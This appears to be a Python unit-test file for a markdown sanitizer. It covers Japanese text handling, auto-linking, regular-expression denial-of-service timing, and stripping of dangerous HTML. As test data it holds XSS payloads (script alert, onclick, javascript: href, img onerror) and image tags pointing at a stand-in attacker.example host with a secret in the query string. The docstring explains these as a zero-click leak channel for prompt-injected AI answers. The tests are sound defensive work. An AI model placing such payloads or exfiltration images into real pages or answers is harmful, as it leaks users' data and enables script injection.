"""Unit tests for render_markdown (sanitize.py)."""

import time

import pytest

from web.sanitize import render_markdown


class TestRenderMarkdown:
    def test_basic_markdown(self):
        result = render_markdown("**太字**")
        assert "<strong>太字</strong>" in result

    def test_heading(self):
        result = render_markdown("# 見出し")
        assert "<h1>" in result

    def test_list(self):
        result = render_markdown("- item1\n- item2")
        assert "<li>" in result

    def test_code_block(self):
        result = render_markdown("```\ncode\n```")
        assert "<code>" in result

    def test_link_preserved(self):
        result = render_markdown("[リンク](https://example.com)")
        assert 'href="https://example.com"' in result

    def test_table(self):
        md = "| A | B |\n|---|---|\n| 1 | 2 |"
        result = render_markdown(md)
        assert "<table>" in result

    # XSS prevention tests
    def test_script_tag_stripped(self):
        result = render_markdown("<script>alert('xss')</script>")
        assert "<script>" not in result
        assert "alert" not in result or "<script>" not in result

    def test_onclick_stripped(self):
        result = render_markdown('<div onclick="alert(1)">test</div>')
        assert "onclick" not in result

    def test_javascript_href_stripped(self):
        result = render_markdown('<a href="javascript:alert(1)">click</a>')
        assert "javascript:" not in result

    def test_img_onerror_stripped(self):
        result = render_markdown('<img src="x" onerror="alert(1)">')
        assert "onerror" not in result

    # Allowed tags pass through
    def test_allowed_tags_preserved(self):
        result = render_markdown("*italic* **bold** ~~strike~~")
        assert "<em>" in result
        assert "<strong>" in result

    # URL auto-linkify tests
    def test_plain_url_linkified(self):
        result = render_markdown("ダウンロード: https://example.com/file.csv")
        assert 'href="https://example.com/file.csv"' in result
        assert 'target="_blank"' in result

    def test_existing_markdown_link_not_double_linked(self):
        result = render_markdown("[リンク](https://example.com/page)")
        assert result.count("https://example.com/page") == 1

    def test_url_in_code_block_not_linkified(self):
        result = render_markdown("`https://example.com/code`")
        assert "<a" not in result or 'href="https://example.com/code"' not in result

    def test_presigned_url_linkified(self):
        url = "https://bucket.s3.amazonaws.com/key?X-Amz-Signature=abc123"
        result = render_markdown(f"CSV: {url}")
        assert f'href="{url}"' in result

    def test_single_newline_becomes_line_break(self):
        result = render_markdown("1行目\n2行目")
        assert "<br" in result

    def test_fenced_code_keeps_language_class(self):
        result = render_markdown("```python\nprint(1)\n```")
        assert 'class="language-python"' in result

    def test_allowed_raw_html_passes_through(self):
        result = render_markdown("<u>下線</u>")
        assert "<u>下線</u>" in result

    @pytest.mark.parametrize(
        "text, expected",
        [
            ("これは**「重要」**です", "<strong>「重要」</strong>"),
            ("結果は**50%**でした", "<strong>50%</strong>"),
            ("*「強調」*します", "<em>「強調」</em>"),
        ],
    )
    def test_emphasis_next_to_japanese(self, text, expected):
        assert expected in render_markdown(text)

    def test_emphasis_still_needs_a_closing_marker(self):
        assert "<strong>" not in render_markdown("これは**閉じていない")

    @pytest.mark.parametrize(
        "text", ["//example.com/x", "ftp://example.com", "mailto:a@example.com"]
    )
    def test_only_http_urls_are_autolinked(self, text):
        assert "<a" not in render_markdown(text)

    @pytest.mark.parametrize(
        "text, tag", [("##見出し", "<h2>見出し</h2>"), ("#見出し", "<h1>見出し</h1>")]
    )
    def test_heading_without_space_after_hashes(self, text, tag):
        assert tag in render_markdown(text)

    def test_hashes_inside_code_block_are_kept(self):
        result = render_markdown("```\n#include <stdio.h>\n```")
        assert "<h1>" not in result
        assert "#include" in result


class TestRenderMarkdownCost:
    """Rendering time must stay roughly linear in the input (CWE-1333).

    The check compares the time for an input with the time for the same input
    four times longer, instead of an absolute bound, so a slow CI runner (or
    coverage tracing) does not make it fail. Linear growth gives about 4x;
    the former Python-Markdown grew quadratically to cubically (16x-64x).
    """

    _GROWTH = 4
    _MAX_RATIO = 8.0

    @staticmethod
    def _best_of(text: str, runs: int = 3) -> float:
        timings = []
        for _ in range(runs):
            started = time.perf_counter()
            render_markdown(text)
            timings.append(time.perf_counter() - started)
        return min(timings)

    @pytest.mark.parametrize(
        "unit, count",
        [
            ("`", 20000),
            ("[", 2000),
            ("<code>", 2000),
            ("` ", 2000),
            ("##あ\n", 2000),
        ],
        ids=[
            "backticks",
            "brackets",
            "unclosed-code",
            "spaced-backticks",
            "headings",
        ],
    )
    def test_pathological_input_grows_linearly(self, unit, count):
        small = self._best_of(unit * count)
        large = self._best_of(unit * count * self._GROWTH)
        assert large / small < self._MAX_RATIO, (
            f"{count}x -> {count * self._GROWTH}x took {small:.4f}s -> {large:.4f}s"
        )


class TestImagesAreNotRendered:
    """An image URL is fetched as soon as the page opens, so a prompt-injected
    answer must not be able to place one at all (zero-click leak)."""

    @pytest.mark.parametrize(
        "text",
        [
            '<img src="https://attacker.example/p.png?d=secret" alt="x">',
            '<img src="//attacker.example/p.png">',
            "![x](https://attacker.example/p.png?d=secret)",
        ],
    )
    def test_image_is_removed(self, text):
        result = render_markdown(text)
        assert "<img" not in result
        assert "attacker.example" not in result

    def test_off_origin_link_is_kept(self):
        # A link needs a click, so it is not a zero-click channel.
        result = render_markdown("[資料](https://example.com/doc)")
        assert 'href="https://example.com/doc"' in result
